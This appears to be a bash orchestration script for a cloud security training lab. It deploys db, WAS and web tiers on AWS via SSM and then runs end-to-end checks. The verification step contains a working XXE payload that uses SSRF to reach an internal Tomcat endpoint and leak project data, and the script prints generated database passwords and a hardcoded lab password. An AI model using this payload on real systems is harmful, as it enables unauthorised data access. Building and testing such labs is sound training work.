#!/usr/bin/env bash
# =============================================================================
# orchestrate-new-env.sh — AWS CloudShell(또는 MFA 충족 제어노드)에서 1회 실행하면
#   db -> was -> web 3개 인스턴스를 발견/기동하고, .env 를 base64 로 SSM 직접 주입(S3 미사용),
#   역할별 sparse-checkout + install 을 순서대로 수행한 뒤 계층/E2E 검증까지 한다.
#
# 사용(CloudShell):
#   git clone https://github.com/gitkyeongmin/sk-shields-cloud-security-lab.git sk && cd sk
#   bash scripts/orchestrate-new-env.sh 2>&1 | tee /tmp/orch.log
#
# 제약 준수: 보안설정(SG/IAM/NACL/IMDS) 변경 없음. 대상은 db/was/web 3개뿐.
#   .env/password 는 이 제어노드와 각 인스턴스 /tmp 에만 존재(커밋/푸시 안 함, S3 미사용).
# =============================================================================
set -uo pipefail
REGION="${AWS_REGION:-${AWS_DEFAULT_REGION:-ap-northeast-2}}"
REPO_URL="https://github.com/gitkyeongmin/sk-shields-cloud-security-lab.git"
log(){ printf '\033[1;34m[*]\033[0m %s\n' "$*"; }
ok(){  printf '\033[1;32m[OK]\033[0m %s\n' "$*"; }
die(){ printf '\033[1;31m[X]\033[0m %s\n' "$*" >&2; exit 1; }

idof(){ aws ec2 describe-instances --region "$REGION" \
  --filters "Name=tag:Name,Values=$1" "Name=instance-state-name,Values=pending,running,stopping,stopped" \
  --query "Reservations[].Instances[].InstanceId" --output text 2>/dev/null; }
ipof(){ aws ec2 describe-instances --region "$REGION" --instance-ids "$1" \
  --query "Reservations[].Instances[].PrivateIpAddress" --output text 2>/dev/null; }
stateof(){ aws ec2 describe-instances --region "$REGION" --instance-ids "$1" \
  --query "Reservations[].Instances[].State.Name" --output text 2>/dev/null; }

log "0) 대상 인스턴스 조회 (db/was/web)"
DB=$(idof diaglab-ec2-db-s1); WAS=$(idof diaglab-ec2-was-s1); WEB=$(idof diaglab-ec2-web-s1)
[ -n "$DB" ] && [ -n "$WAS" ] && [ -n "$WEB" ] || die "인스턴스 조회 실패 (db=$DB was=$WAS web=$WEB) — 권한/리전 확인"
ok "db=$DB  was=$WAS  web=$WEB"

log "1) 중지된 인스턴스 기동 + running + SSM Online 대기"
for i in "$DB" "$WAS" "$WEB"; do
  st=$(stateof "$i"); if [ "$st" != running ]; then log "start $i ($st)"; aws ec2 start-instances --region "$REGION" --instance-ids "$i" >/dev/null; fi
done
aws ec2 wait instance-running --region "$REGION" --instance-ids "$DB" "$WAS" "$WEB"
for i in "$DB" "$WAS" "$WEB"; do
  p=""; for n in $(seq 1 40); do
    p=$(aws ssm describe-instance-information --region "$REGION" --filters "Key=InstanceIds,Values=$i" --query "InstanceInformationList[].PingStatus" --output text 2>/dev/null)
    [ "$p" = Online ] && break; sleep 10
  done
  [ "$p" = Online ] || die "SSM Online 실패: $i (SSM agent/endpoint/역할 확인 — 보안설정 수정은 하지 않음)"
done
ok "3개 모두 running + SSM Online"

DBIP=$(ipof "$DB"); WASIP=$(ipof "$WAS"); WEBIP=$(ipof "$WEB")
ok "IP  db=$DBIP  was=$WASIP  web=$WEBIP"

log "2) .env 생성 (발견된 IP + 정책 충족 임의 비밀번호; \$ \" ' \\ 제외)"
rnd(){ tr -dc 'A-Za-z0-9' </dev/urandom | head -c "${1:-12}"; }
# 환경변수로 지정하면 그 값을 쓴다(기설치 DB 의 기존 root 비번 재사용 등). 없으면 임의 생성.
ROOTPW="${DB_ROOT_PASSWORD:-Rb$(rnd 12)#4k}"
APPPW="${APP_DB_PASSWORD:-Wa$(rnd 12)#7m}"
# MySQL Connector/J: dev.mysql.com 미러 502 대비 Maven Central 기본값(환경변수로 교체 가능)
CONNURL="${CONNECTOR_JAR_URL:-https://repo1.maven.org/maven2/com/mysql/mysql-connector-j/8.4.0/mysql-connector-j-8.4.0.jar}"
ENVCONTENT=$(cat <<EOF2
WEB_PRIVATE_IP=$WEBIP
WAS_PRIVATE_IP=$WASIP
DB_PRIVATE_IP=$DBIP
WEB_HTTP_PORT=80
WEB_8081_PORT=8081
WEB_8082_PORT=8082
WAS_HTTP_PORT=8080
APP_CONTEXT=/app
VULN_CONTEXT=/a01-vuln
SECURE_CONTEXT=/a01-upload
DB_HOST=$DBIP
DB_PORT=3306
DB_NAME=agency_db
DB_SSLMODE=REQUIRED
APP_DB_USER=WasToDb
APP_DB_PASSWORD=$APPPW
APP_DB_ALLOWED_HOST=$WASIP
DB_ROOT_PASSWORD=$ROOTPW
RHEL_RELEASE=9.8
HTTPD_PKG=httpd
JDK_PKG=java-17-openjdk-devel
TOMCAT_PKG=tomcat
SERVLET_API_JAR=/usr/share/java/tomcat/tomcat-servlet-api.jar
MYSQL_VERSION=8.4
CONNECTOR_JAR_URL=$CONNURL
CONNECTOR_JAR_PATH=/opt/diaglab/lib/mysql-connector-j.jar
DIAGLAB_HOME=/opt/diaglab
TOMCAT_WEBAPPS=/var/lib/tomcat/webapps
TOMCAT_UPLOADS=/var/lib/tomcat/diaglab/uploads
DB_PROPERTIES_PATH=/etc/tomcat/diaglab-db.properties
LAB_TEST_USER=labtester
LAB_TEST_PASSWORD=Xxe-Lab-2026!
LAB_TEST_ROLE=PARTNER
IMDS_HTTP_TOKENS=required
EOF2
)
ENVB64=$(printf '%s\n' "$ENVCONTENT" | base64 -w0)
ok ".env 준비 (DB_ROOT/APP_DB 비밀번호 생성됨 — 요약은 마지막에 출력)"

# --- SSM 원격 실행 헬퍼 ---
send_wait(){ # name instance-id  (스크립트는 stdin)
  local name="$1" id="$2" sc b64 cid st
  sc="$(cat)"; b64="$(printf '%s' "$sc" | base64 -w0)"
  cid=$(aws ssm send-command --region "$REGION" --instance-ids "$id" \
    --document-name AWS-RunShellScript --comment "$name" --timeout-seconds 3600 \
    --parameters "commands=echo $b64 | base64 -d | bash" \
    --query "Command.CommandId" --output text) || { echo "[$name] send 실패"; return 1; }
  log "[$name] CommandId=$cid 실행 중..."
  for n in $(seq 1 150); do
    st=$(aws ssm get-command-invocation --region "$REGION" --command-id "$cid" --instance-id "$id" --query Status --output text 2>/dev/null)
    case "$st" in Success|Failed|Cancelled|TimedOut) break;; esac; sleep 10
  done
  echo "[$name] STATUS=$st"
  aws ssm get-command-invocation --region "$REGION" --command-id "$cid" --instance-id "$id" --query "StandardOutputContent" --output text 2>/dev/null | tail -40
  local err; err=$(aws ssm get-command-invocation --region "$REGION" --command-id "$cid" --instance-id "$id" --query "StandardErrorContent" --output text 2>/dev/null | tail -15)
  [ -n "$err" ] && { echo "--- stderr ---"; echo "$err"; }
  [ "$st" = Success ]
}

install_tier(){ # name id "sparse dirs" "install cmd"
  local name="$1" id="$2" sparse="$3" inst="$4"
  send_wait "$name install" "$id" <<EOF3
set -e
command -v git >/dev/null || dnf install -y git
cd /tmp && rm -rf sk-lab && git clone --filter=blob:none --no-checkout $REPO_URL sk-lab && cd sk-lab
git sparse-checkout init --cone && git sparse-checkout set $sparse scripts/verify && git checkout main
echo '$ENVB64' | base64 -d > .env && chmod 600 .env
$inst
EOF3
}

log "3) 계층 순서 설치: db -> was -> web"
install_tier "db"  "$DB"  "scripts/db database"                                       "sudo -E bash scripts/db/install-db.sh"   || die "db 설치 실패(위 로그 확인)"
install_tier "was" "$WAS" "scripts/was migration/was migration/tools migration/examples migration/web" "sudo -E bash scripts/was/install-was.sh" || die "was 설치 실패(위 로그 확인)"
install_tier "web" "$WEB" "scripts/web migration/web"                                  "sudo -E bash scripts/web/install-web.sh" || die "web 설치 실패(위 로그 확인)"
ok "3계층 설치 완료"

log "4) 검증: 계층 점검 + PDF(비인가 DB 조회) E2E + DB 교차검증"
send_wait "verify-web" "$WEB" <<'EOF4'
set +e
cd /tmp/sk-lab
bash scripts/verify/verify-tiers.sh web
WEB=http://127.0.0.1:8081; CJ=$(mktemp)
cat > /tmp/xxe.xml <<'XML'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE report [ <!ENTITY xxe SYSTEM "http://127.0.0.1:8080/a01-vuln/internal/project?project_id=1"> ]>
<report><title>Audit</title><content>&xxe;</content></report>
XML
echo -n "[E2E-1] internal 직접(403 기대): "; curl -s -o /dev/null -w "%{http_code}\n" "$WEB/a01-vuln/internal/project?project_id=1"
echo "[E2E-2] login:"; curl -s -c "$CJ" --data 'username=labtester&password=Xxe-Lab-2026!' "$WEB/a01-vuln/login"; echo
R=$(curl -s -b "$CJ" -F project_id=1 -F 'file=@/tmp/xxe.xml;type=text/xml' "$WEB/a01-vuln/upload"); echo "[E2E-3] upload: $(echo "$R"|tr '\n' ' ')"
DOC=$(echo "$R"|awk -F= '/doc_id/{print $2}')
echo "[E2E-4] preview in-band 유출(project_code/name 기대):"
curl -s -b "$CJ" -H 'X-Document-Preview: 1' --data "doc_id=$DOC" -w "\n[HTTP %{http_code}]\n" "$WEB/a01-vuln/preview"
EOF4

send_wait "verify-was" "$WAS" <<'EOF5'
set +e
cd /tmp/sk-lab; bash scripts/verify/verify-tiers.sh was
echo "--- WAS Tomcat 127.0.0.1 SSRF 로그 ---"
sudo grep "^127.0.0.1" /var/log/tomcat/localhost_access_log.$(date +%F).txt 2>/dev/null | grep "a01-vuln/internal/project" | tail -4
EOF5

send_wait "verify-db" "$DB" <<EOF6
set +e
cd /tmp/sk-lab; bash scripts/verify/verify-tiers.sh db
echo "--- DB 교차검증 (previewer 86 vs project1 owner) ---"
sudo mysql -u root -p'$ROOTPW' agency_db -e "SELECT doc_id,project_id,user_id,status FROM documents WHERE user_id=86 ORDER BY doc_id DESC LIMIT 5; SELECT project_id,project_code,user_id AS owner FROM projects WHERE project_id=1;" 2>/dev/null
EOF6

echo
ok "완료. 요약"
echo "  db-s1 : $DB  ($DBIP)"
echo "  was-s1: $WAS ($WASIP)"
echo "  web-s1: $WEB ($WEBIP)"
echo "  DB    : agency_db / root 비번: $ROOTPW"
echo "  앱계정: WasToDb@$WASIP / $APPPW  (REQUIRE SSL, 최소권한)"
echo "  실습  : labtester / Xxe-Lab-2026!"
echo "  (비밀번호는 이 제어노드 화면에만 출력됨 — git/S3 로 가지 않음)"
